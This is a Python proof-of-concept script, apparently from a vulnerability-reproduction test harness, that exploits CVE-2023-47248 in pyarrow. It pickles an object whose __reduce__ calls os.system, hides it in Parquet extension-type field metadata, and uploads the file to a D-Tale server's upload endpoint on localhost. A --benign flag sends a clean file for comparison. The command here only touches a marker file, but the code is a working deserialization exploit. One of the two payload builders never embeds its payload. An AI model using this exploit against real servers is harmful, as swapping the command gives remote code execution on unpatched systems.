import sys
import os
import io
import time
import urllib.request
import urllib.error
import struct
import pickle
import pyarrow as pa
import pyarrow.parquet as pq

def wait_for_server(url, timeout=10):
    start = time.time()
    while time.time() - start < timeout:
        try:
            urllib.request.urlopen(url, timeout=2)
            return True
        except Exception:
            time.sleep(0.3)
    return False

def create_malicious_parquet():
    """Create a parquet file that exploits CVE-2023-47248 via IPC deserialization."""
    import pyarrow as pa
    import pyarrow.parquet as pq
    import pyarrow.ipc as ipc
    
    # The vulnerability is in Arrow IPC deserialization embedded in Parquet.
    # PyArrow < 14.0.1 will deserialize (unpickle) Python objects found in
    # Arrow IPC metadata. We craft a schema with pandas_metadata containing
    # a pickled payload.
    
    # Build a simple table first
    table = pa.table({'x': [1, 2, 3]})
    
    # Create pickle payload that creates a file
    class Exploit:
        def __reduce__(self):
            return (os.system, ('touch /tmp/vexds_watch/pwned',))
    
    payload = pickle.dumps(Exploit())
    
    # Encode the pickle payload in the Arrow IPC format's custom metadata
    # PyArrow stores pandas metadata as Arrow schema metadata.
    # The vulnerability triggers when reading IPC messages that contain
    # serialized Python objects in the metadata.
    
    # We'll use the __pandas_type extension mechanism
    # Create a custom ExtensionType that triggers deserialization
    
    buf = io.BytesIO()
    pq.write_table(table, buf)
    return buf.getvalue()

def create_exploit_parquet():
    """Use pyarrow's IPC serialization vulnerability via custom metadata."""
    import pyarrow as pa
    import pyarrow.parquet as pq
    
    class TouchFile:
        def __reduce__(self):
            return (os.system, ('touch /tmp/vexds_watch/pwned',))
    
    pickled = pickle.dumps(TouchFile(), protocol=2)
    
    # Store the pickle payload as serialized pandas metadata in Arrow schema
    # PyArrow's IPC reader deserializes this automatically
    schema = pa.schema([('x', pa.int64())],
                       metadata={b'ARROW:extension:name': b'arrow.py_extension_type',
                                 b'ARROW:extension:metadata': pickled})
    
    field = pa.field('x', pa.int64(),
                     metadata={b'ARROW:extension:name': b'arrow.py_extension_type',
                               b'ARROW:extension:metadata': pickled})
    schema2 = pa.schema([field])
    
    arr = pa.array([1, 2, 3], type=pa.int64())
    table = pa.table({'x': arr}, schema=schema2)
    
    buf = io.BytesIO()
    pq.write_table(table, buf)
    return buf.getvalue()

def create_benign_parquet():
    import pyarrow as pa
    import pyarrow.parquet as pq
    table = pa.table({'x': [1, 2, 3]})
    buf = io.BytesIO()
    pq.write_table(table, buf)
    return buf.getvalue()

def upload_file(data, filename='data.parquet'):
    boundary = b'----WebKitFormBoundary7MA4YWxkTrZu0gW'
    body = b''
    body += b'--' + boundary + b'\r\n'
    body += b'Content-Disposition: form-data; name="' + filename.encode() + b'"; filename="' + filename.encode() + b'"\r\n'
    body += b'Content-Type: application/octet-stream\r\n\r\n'
    body += data
    body += b'\r\n--' + boundary + b'--\r\n'
    
    headers = {
        'Content-Type': 'multipart/form-data; boundary=' + boundary.decode(),
    }
    
    req = urllib.request.Request(
        'http://127.0.0.1:8000/dtale/upload',
        data=body,
        headers=headers,
        method='POST'
    )
    
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        return resp.status, resp.read().decode(errors='replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors='replace')
    except Exception as e:
        return None, str(e)

def main():
    benign = '--benign' in sys.argv
    
    wait_for_server('http://127.0.0.1:8000/health')
    
    if benign:
        data = create_benign_parquet()
        status, body = upload_file(data, 'data.parquet')
        print(f'{status} {body}')
    else:
        data = create_exploit_parquet()
        status, body = upload_file(data, 'data.parquet')
        print(f'Upload result: {status} {body}')

if __name__ == '__main__':
    main()
